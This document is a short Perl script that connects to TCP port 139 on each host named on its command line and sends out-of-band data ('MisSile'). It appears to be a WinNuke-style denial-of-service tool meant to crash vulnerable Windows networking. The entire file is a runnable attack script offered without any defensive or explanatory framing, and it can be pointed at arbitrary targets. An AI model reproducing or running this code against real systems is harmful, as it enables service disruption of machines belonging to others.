#!/usr/bin/perl -w
use strict;
use IO::Socket;
use IO::Handle;

while(my $host = shift)
{
    my $s = new IO::Socket::INET(PeerAddr => $host, 
				 PeerPort => 139,
				 Proto => 'tcp', 
				 Type => SOCK_STREAM) or die "Connect $!";
    print "Connected to ", $s->peerhost . ',' . $s->peerport,  "\n";
    $s->send("MisSile", MSG_OOB);
    $s->close();
}

